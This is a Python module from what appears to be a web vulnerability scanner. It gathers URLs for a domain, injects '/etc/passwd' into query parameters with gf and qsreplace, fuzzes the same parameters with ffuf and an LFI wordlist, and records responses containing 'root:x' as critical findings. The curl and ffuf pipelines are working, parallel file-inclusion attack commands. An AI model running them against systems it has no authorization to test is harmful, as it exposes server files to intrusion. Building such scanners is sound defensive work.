"""LFI (Local File Inclusion) detection module."""
import shutil
import os
from datetime import datetime
from core.executor import run_command, get_queue


async def run_lfi(domain: str, scan_id: str, project_id: str, db, config: dict) -> list:
    q = get_queue(scan_id)
    findings = []
    tool_paths = config.get("tool_paths", {})
    timeout = config.get("scan_timeout", 300)
    wordlists = config.get("wordlists", {})

    alive_file = f"/tmp/{scan_id}_alive.txt"
    urls_file = f"/tmp/{scan_id}_urls.txt"
    lfi_file = f"/tmp/{scan_id}_lfi.txt"
    lfi2_file = f"/tmp/{scan_id}_lfi2.txt"

    gau = tool_paths.get("gau", "gau")
    gf = tool_paths.get("gf", "gf")
    httpx = tool_paths.get("httpx", "httpx")
    ffuf = tool_paths.get("ffuf", "ffuf")
    qsreplace = tool_paths.get("qsreplace", "qsreplace")
    lfi_wordlist = wordlists.get("lfi", "/usr/share/wordlists/lfi.txt")

    # Collect URLs from alive hosts
    if shutil.which(gau):
        await q.put({"line": "[LFI] Collecting URLs from alive hosts...", "scan_id": scan_id})
        await run_command(f"cat {alive_file} | {gau} | anew {urls_file}", scan_id, project_id, db, timeout)

    # LFI via gau + gf
    if shutil.which(gf) and os.path.exists(urls_file) and shutil.which(qsreplace):
        await q.put({"line": "[LFI] Testing with /etc/passwd payload...", "scan_id": scan_id})
        await run_command(
            f"""cat {urls_file} | {gf} lfi | {qsreplace} "/etc/passwd" | xargs -I% -P 25 sh -c 'curl -s "%" 2>&1 | grep -q "root:x" && echo "VULN: %"' | anew {lfi_file}""",
            scan_id, project_id, db, timeout
        )
    else:
        await q.put({"line": "[SKIP] gf/qsreplace not found or no URLs collected", "scan_id": scan_id})

    # LFI via wordlist
    # Ensure wordlist exists, if not use the one we just created in the current dir
    lfi_wordlist_path = lfi_wordlist if os.path.isabs(lfi_wordlist) else os.path.join(os.getcwd(), lfi_wordlist)
    if not os.path.exists(lfi_wordlist_path):
        lfi_wordlist_path = os.path.join(os.getcwd(), "lfi.txt")

    if shutil.which(ffuf) and os.path.exists(urls_file) and shutil.which(qsreplace):
        await q.put({"line": "[LFI] Testing parameters with wordlist...", "scan_id": scan_id})
        # Use ffuf to fuzz parameters. We replace param values with FUZZ and then hit with ffuf.
        # Added grep "FUZZ" to filter out URLs where qsreplace didn't find a parameter.
        await run_command(
            f"""cat {urls_file} | grep "=" | {qsreplace} "FUZZ" | grep "FUZZ" | xargs -I% -P 5 {ffuf} -u "%" -w {lfi_wordlist_path} -mr "root:x" -s | anew {lfi2_file}""",
            scan_id, project_id, db, timeout
        )
    else:
        await q.put({"line": "[SKIP] ffuf/qsreplace or wordlist not found", "scan_id": scan_id})

    # Parse results
    for fpath in [lfi_file, lfi2_file]:
        try:
            with open(fpath, "r") as f:
                for line in f:
                    url = line.strip()
                    if not url:
                        continue
                    doc = {
                        "project_id": project_id,
                        "scan_id": scan_id,
                        "type": "lfi",
                        "url": url,
                        "severity": "critical",
                        "detail": f"LFI detected: {url}",
                        "tool": "lfi",
                        "found_at": datetime.utcnow()
                    }
                    await db.findings.insert_one(doc)
                    findings.append(doc)
        except FileNotFoundError:
            pass

    await q.put({"line": f"[LFI] Complete — {len(findings)} findings", "scan_id": scan_id})
    return findings
